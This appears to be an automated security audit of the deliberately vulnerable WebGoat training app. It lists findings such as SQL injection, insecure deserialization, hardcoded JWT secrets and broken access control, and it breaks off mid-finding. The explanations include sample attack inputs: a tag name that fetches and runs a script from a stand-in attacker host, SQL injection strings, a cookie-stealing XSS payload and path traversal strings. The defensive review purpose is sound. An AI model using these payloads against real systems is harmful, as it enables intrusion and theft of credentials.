
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] GitHub Actions script injection via `github.ref_name` in `run` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `github.ref_name` is interpolated directly into a `run:` shell script. A tag name such as `v1$(curl attacker.sh|sh)` (or containing backticks/newlines) is attacker-controlled shell code that executes on the runner. Since the workflow runs with `contents: write` and has access to `secrets.DOCKERHUB_TOKEN`, an attacker who can push a tag (any user with write access, or via a compromised collaborator account) achieves arbitrary code execution in CI, exfiltration of the Docker Hub token/GITHUB_TOKEN, and can push malicious images or modify the repo. Fix: pass the value via `env:` and quote it, e.g. `env: TAG: ${{ github.ref_name }}` then use `"$TAG"`.

### [LOW] Third-party actions pinned to mutable tags
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-1357
- **Evidence**:
```
uses: softprops/action-gh-release@v3
...
uses: devops-infra/action-commit-push@v1.5.0
uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: These actions are referenced by mutable version tags rather than commit SHAs. If the upstream repository or tag is compromised, malicious code runs in this workflow with `contents: write`, `pull-requests: write`, and the `GITHUB_TOKEN`, enabling supply-chain compromise of releases. Pin to full commit SHAs.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (multiple known RCE/deserialization CVEs)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 predates the security framework introduced in 1.4.18 and is affected by numerous CVEs allowing remote code execution and arbitrary file deletion when untrusted XML is deserialized (e.g., CVE-2021-21344, CVE-2021-29505, CVE-2020-26217). WebGoat ships this version as a runtime dependency (`com.thoughtworks.xstream:xstream`, line 334-336); any lesson/endpoint that deserializes user-supplied XML with it is exploitable to RCE. The comment "do not update necessary for lesson" indicates it is pinned intentionally, but it remains a real vulnerable dependency in the built artifact.

### [MEDIUM] Vulnerable dependency: JJWT 0.9.1 (insecure JWT handling, known CVEs)
- **File**: `pom.xml:80`
- **CWE**: CWE-1104
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: jjwt 0.9.1 is affected by CVE-2019-17359 (uncaught exception leading to DoS on malformed JWTs) and lacks the hardening of later 0.11+/0.12 releases, including enforcement of strong signature algorithms and rejection of weak keys. Since it is a runtime dependency used in JWT-related lessons, tokens processed with it may be vulnerable to algorithm-confusion or weak-key attacks depending on usage.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization Leading to Command Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes a command derived from deserialized attacker-controlled data (`taskAction`) inside `readObject`. Any endpoint that deserializes a `VulnerableTaskHolder` from untrusted input lets an attacker craft a serialized object with a `taskAction` such as `ping <host>` or `sleep <args>` (under 22 chars, e.g. `ping -c3 host`), achieving arbitrary command execution on the server. The timestamp check only requires the object to be freshly serialized, which the attacker controls. Additionally, even without this gadget, the presence of a `readObject` with side effects makes the class a deserialization gadget; the `Runtime.exec` call with attacker-controlled string is the concrete exploitable sink (CWE-78 command injection via deserialization).

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Use of NoOpPasswordEncoder stores passwords in plaintext
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are compared and stored without hashing. Any database read access (SQLi, backup leak) exposes all user credentials in plaintext, and credentials are reusable against other systems. Should use BCrypt/Argon2.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: All state-changing endpoints (including authenticated POSTs like `/mail` and lesson services) can be invoked cross-site from an attacker page using the victim's session cookie, enabling CSRF attacks such as forging requests on behalf of logged-in users.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's headers removes default protections (X-Content-Type-Options, X-XSS-Protection, cache-control, HSTS, frame-options). Responses can be sniffed, cached, and framed, facilitating XSS exploitation and clickjacking.

### [MEDIUM] Unauthenticated actuator endpoints exposed
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All actuator endpoints are publicly accessible without authentication. Depending on enabled endpoints, this can leak environment variables/secrets (`/actuator/env`), configuration, health details, or allow shutdown/heapdump, aiding further attacks.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control — any user can send email as any recipient
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-282 (or CWE-639)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint accepts a fully attacker-controlled `Email` object, including the `recipient` and `sender` fields, without verifying the sender matches the authenticated user or that the recipient is valid. Any authenticated user (or anonymous user if `/mail` is not protected) can forge emails addressed to any other user. Since lessons use the mailbox to deliver "verification codes"/password-reset style content, this enables phishing and social-engineering attacks against other users within the application.

### [HIGH] Broken access control — any user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-284
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete operation is not scoped to the authenticated user (`authentication.getName()` is never used) and calls `mailboxRepository.deleteAll()`, removing every user's emails. Any user with access to this endpoint can destroy other users' mailbox data, breaking integrity and availability of lesson state for all users. It should be `deleteByRecipient(username)`.

### [MEDIUM] Unauthenticated fallback to "anonymous" user on mailbox endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:36`
- **CWE**: CWE-306
- **Evidence**:
```java
String username = (null != authentication) ? authentication.getName() : "anonymous";
```
- **Explanation**: Instead of requiring authentication, the controller silently falls back to the shared identity `"anonymous"` when no `Authentication` is present. If the security configuration does not explicitly lock down `/mail/**`, unauthenticated callers share a common mailbox (read/write/delete) and can read emails intended for the anonymous pseudo-user, and combined with the POST/DELETE issues above, manipulate that shared state without any credentials. The endpoint should reject unauthenticated requests rather than defaulting to a shared identity.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. A username containing a double quote (e.g. `foo" ; DROP SCHEMA x; --`) breaks out of the quoted identifier and allows arbitrary SQL execution against the database. Since `addUser` accepts attacker-controlled usernames, an attacker can execute arbitrary SQL statements (data exfiltration, modification, or destruction of other users' schemas).

### [HIGH] Passwords stored in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```java
 * the new (plain-text) password – stored as-is because WebGoat uses
 * {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are persisted unhashed (the Javadoc explicitly states `NoOpPasswordEncoder` is used and the new password is stored as-is). Anyone with database read access (SQL injection, backup leak, log exposure) obtains all user credentials in clear text, and the same password may be reused elsewhere. Passwords should be hashed with a strong adaptive hash (bcrypt/Argon2).

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via security-question key manipulation
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The verification only checks the answers for the keys `secQuestion0` and `secQuestion1` *if those keys are present*. The only other constraint is that the submitted map has exactly 2 entries (line 59). An attacker who knows/guesses the target `userId` can submit any two arbitrary parameters — e.g. `secQuestion2=foo&secQuestion3=bar` — which satisfy the size check, skip both `containsKey` checks, and cause `verifyAccount` to return `true`. This bypasses the security-question verification entirely, granting account recovery/access without knowing the answers. Additionally, the `userId` parameter is never used to look up per-user questions (verification is always against the single hardcoded `verifyUserId`), so the check is not bound to the account being verified.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string-concatenated query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the query is built by concatenating attacker-controlled request parameters (`username_login`, `password_login`) directly into the SQL string, so the prepared statement provides no parameterization. An attacker can bypass authentication by sending e.g. `username_login=Larry&password_login=' OR '1'='1` (or use `';--` variants), making the WHERE clause always true. A successful login returns the challenge flag via `flags.getFlag(5)`, and depending on DB configuration the injection could also be leveraged for UNION-based data extraction or stacked queries. Impact: authentication bypass and disclosure of the secret flag; potential further database compromise.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [LOW] RSA key generation allows weak public exponent e=3
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE-326** (Inadequate Encryption Strength)
- **Evidence**:
```java
new RSAKeyGenParameterSpec(
    2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key generator randomly selects a public exponent from the Fermat primes, including e=3. Keys generated with e=3 are more susceptible to known cryptanalytic attacks (e.g., certain padding-oracle and broadcast-signature attacks, and easier lattice-based forgery of signatures without proper padding). The exponent should be fixed to 65537, which is the modern standard. Impact is limited here since signatures use SHA256withRSA (proper padding), so this is a weakness in key strength rather than a directly exploitable break.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [LOW] Use of weak hash algorithm MD5
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is a cryptographically broken hash function (practical collision attacks, fast brute-forcing of unsalted short secrets). Here it is used to hash low-entropy secrets from a fixed dictionary (`SECRETS`), so the MD5 hash exposed via `/crypto/hashing/md5` can be trivially reversed with a rainbow table or by hashing the five known candidates. Note: this file is part of the WebGoat training application, where the weakness is an intentional lesson artifact rather than production code.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Unsafe deserialization of attacker-controlled base64 input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The endpoint takes a user-supplied `token` parameter, base64-decodes it, and passes it directly to native Java `ObjectInputStream.readObject()` with no allow-listing or look-ahead deserialization filter (`ObjectInputFilter`). Any gadget class present on the application classpath can be triggered during deserialization, enabling remote code execution (e.g., via known gadget chains such as Commons Collections) or denial of service. The subsequent `instanceof VulnerableTaskHolder` check occurs only *after* `readObject()` has already executed the deserialization side effects, so it provides no protection. The `VulnerableTaskHolder` class itself (from `org.dummy.insecure.framework`) executes commands from the deserialized data, making exploitation direct. While this is an intentionally vulnerable lesson endpoint, in a deployed instance it is a real, unauthenticated-to-lesson-user RCE primitive.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session IDs generated with `java.util.Random` and a sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are built from a monotonically incrementing counter seeded with `java.util.Random` (not `SecureRandom`) concatenated with the current epoch millisecond. An attacker who obtains one or two legitimate session IDs can recover the seed/counter state (the timestamp part is guessable within a narrow window) and predict subsequent session IDs, then replay them via the `sessions.contains(...)` check at line 41 to hijack other users' sessions. This is a session-hijacking flaw (broken session management), exploitable by any attacker who can observe a victim's session ID or trigger session issuance.

### [MEDIUM] Probabilistic auto-authentication grants sessions to unauthenticated users
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-60`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
protected void authorizedUserAutoLogin() {
    if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
      Authentication authentication = AUTHENTICATION_SUPPLIER.get();
      authentication.setAuthenticated(true);
      addSession(authentication.getId());
    }
  }
```
- **Explanation**: Any unauthenticated request has a 25% chance of being issued an authenticated session without any credential check. An attacker can simply send repeated unauthenticated requests (with empty session IDs) until `setAuthenticated(true)` is granted, bypassing authentication entirely. The newly authenticated session ID is also stored in the shared session queue, making it guessable/replayable by other users.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken access control — IDOR allows editing another user's profile
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an arbitrary `userId` path parameter and a request body containing `userId`, `color`, and `role`. Although the authenticated user's ID (`authUserId`) is retrieved, it is never used to verify that the caller is authorized to modify the target profile — the code explicitly skips the authorization check. Any authenticated user can PUT to `/IDOR/profile/{anyUserId}` and modify another user's profile, including setting an arbitrary `role` value (e.g., a privileged role ≤ 1). The modified profile is persisted in the session, so the tampered data can be used later. Impact: horizontal privilege escalation / unauthorized modification of other users' data. (Note: this is intentional in WebGoat, but it is a real broken-access-control flaw in the code as written.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing horizontal access control on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {
  ...
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint accepts an attacker-supplied `userId` path variable and returns the corresponding user profile without verifying that the authenticated user is authorized to view it. Any user who authenticates as `tom` (session value `idor-authenticated-as`) can request another user's ID (e.g., `2342388`) and retrieve that profile's data. The code even contains a comment acknowledging the missing horizontal access control check. Impact: unauthorized disclosure of other users' personal data (broken access control / IDOR). Note: this appears to be intentionally vulnerable lesson code in WebGoat; if deployed outside a controlled training environment, it must not be exposed.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and password
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The JWT signing secret and the login password are hardcoded in source. Anyone with access to the codebase (or the compiled artifact) can forge arbitrary HS512-signed tokens with any claims (e.g., `admin: true`, any user), completely bypassing authentication, and can log in as Jerry.

### [MEDIUM] Expired JWT accepted for refresh-token flow
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: When the presented access token is expired, the exception handler still extracts the user claim and proceeds with the refresh flow. An attacker holding an expired token (which should be fully invalid) plus a stolen/known refresh token can mint new valid tokens indefinitely; the expiration control on the access token is effectively bypassed. Additionally, the token is parsed with `parse()` without requiring expiration validation, and the user identity is taken from the attacker-supplied token rather than being bound to the refresh token, so any valid refresh token can be exchanged for tokens for any username.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [MEDIUM] Weak, hardcoded JWT signing secret chosen from a tiny dictionary
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 key used to sign all tokens is one of only five hardcoded dictionary words, base64-encoded. An attacker can brute-force the secret offline from any issued token (e.g., from `/JWT/secret/gettoken`) in seconds, then forge arbitrary tokens — including one with `username: WebGoat` — that the parser at line 63 will accept, fully bypassing the token-based authentication check. Secrets should be generated randomly at runtime with sufficient entropy and stored securely, not derived from a fixed word list.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC-SH512 signing key is a Base64 encoding of the constant string `victory`, compiled into the source and publicly visible. Any attacker can forge arbitrary JWTs — including setting `admin: true` to invoke `resetVotes` (line 202) or impersonating valid users to cast votes — fully bypassing the token-based authorization.

### [MEDIUM] JWT has no expiration and is issued with a future `iat`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: No `setExpiration` is set, so tokens never expire and cannot be revoked (stateless verification only). Additionally `iat` is set 10 days in the future, which breaks any freshness/age checks. A leaked `access_token` cookie grants permanent access.

### [LOW] Session cookie lacks HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The authentication token cookie is set without `HttpOnly` or `Secure`, so it is readable by JavaScript (enabling theft via XSS) and can be sent over plaintext HTTP, enabling interception.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection in JWT `kid` header used for signing key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes directly from the attacker-controlled JWT header and is concatenated into a SQL query without parameterization. An attacker crafts a token whose header contains e.g. `kid: "' UNION SELECT 'c2VjcmV0a2V5' -- "` (or a value returning a key they know) so the resolver returns an attacker-chosen signing key, letting them forge a validly-signed JWT with `username: "Tom"` and pass verification. Beyond the lesson goal, arbitrary SQL can be executed against the database (data exfiltration/manipulation). Additionally, the raw SQL exception message is returned to the user (line 88), aiding exploitation via error-based injection. Fix: use a `PreparedStatement` with a bound parameter and never reflect SQL errors to the client.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The constructor generates a random admin password and writes it (Base64-encoded, trivially reversible) into the application logs at INFO level. Anyone with read access to log files, log aggregation systems, or log-shipping pipelines can recover the credential and then authenticate as "Admin" via `POST /LogSpoofing/log-bleeding` (line 43 compares against this exact value). Logging secrets is a concrete credential-exposure weakness regardless of the lesson context; the password should never be persisted to logs.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Reflected XSS via unsanitized user input in output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:25-34`
- **CWE**: CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The user-controlled `username` parameter is reflected back in the `output` field of the `AttackResult` response after only replacing newlines with `<br/>`. The only filtering is a blocklist check for the literal strings `<p>` and `<div>` (case-sensitive, trivially bypassed with `<P>`, `<img>`, `<svg>`, `<script>`, event handlers, etc.). An attacker can submit e.g. `<img src=x onerror=alert(document.cookie)>` as `username`, and the injected HTML/JavaScript is rendered in the victim's browser when the response is displayed, enabling session theft or defacement (stored/reflected depending on how the result is rendered). The blocklist approach is ineffective; output should be HTML-encoded contextually.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password hash derived with fast, unsalted-per-user SHA-256 and exposed via display object
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (also CWE-327 / CWE-759)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The code hashes the user's password with a single fast SHA-256 digest instead of a password-hashing KDF (bcrypt/Argon2/PBKDF2), and uses a static, predictable, short salt shared across users. An attacker who obtains the stored hashes (or these `userHash` values, which are placed on a display object intended for admin viewing and could be serialized to responses) can brute-force or precompute (rainbow-table) passwords at billions of guesses per second, since the salt is static and the construction is unsuited to password storage. Impact: offline password recovery for all users.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken access control: user creation endpoint lacks authorization
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
```
- **Explanation**: The `addUser` endpoint accepts an arbitrary `User` object from the request body and persists it without any authentication/authorization check — unlike `usersFixed` (line 65-74), which verifies `currentUser.isAdmin()`. Any authenticated (or, depending on Spring Security config, even unauthenticated) user can POST to `/access-control/users` or `/access-control/users-admin-fix` and create a user, e.g. with `isAdmin: true`, escalating privileges. The client-supplied `User` binding also allows mass assignment of privileged fields such as the admin flag.

### [LOW] Hardcoded password salt constants used to render user data
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-798
- **Evidence**:
```
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: A static, source-controlled salt (`PASSWORD_SALT_SIMPLE` / `PASSWORD_SALT_ADMIN` imported from `MissingFunctionAC`) is used when building `DisplayUser` objects exposed via the user-listing endpoints. Hardcoded cryptographic material in source code allows anyone with code access (or who can read the exposed user list) to derive/verify user password values, undermining password storage.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation against an allowlist. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` that triggers a server-issued 302 redirect to an attacker-controlled site. Because the redirect originates from the trusted application's domain, it can be abused for phishing, malware distribution, and OAuth/token-leak attacks (e.g., redirecting users with sensitive query parameters or fragments to an attacker's server).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via `fullName` parameter in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-44`
- **CWE**: CWE-22
- **Evidence**:
```
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The user-controlled `fullName` parameter is passed unsanitized to `execute()` (in `ProfileUploadBase`), where it is used to construct the destination filename of the uploaded file. An attacker can supply a value like `../../../../../etc/passwd` (or on Windows `..\..\secret.jsp`) to write the uploaded file to arbitrary locations on the server filesystem, outside the intended profile directory. This can lead to overwriting arbitrary files or, if the written location is web-reachable or executed (e.g., a JSP in a webroot), remote code execution. The endpoint accepts any content type (`consumes = ALL_VALUE`) and performs no validation of `fullName` before use.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in file upload destination
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
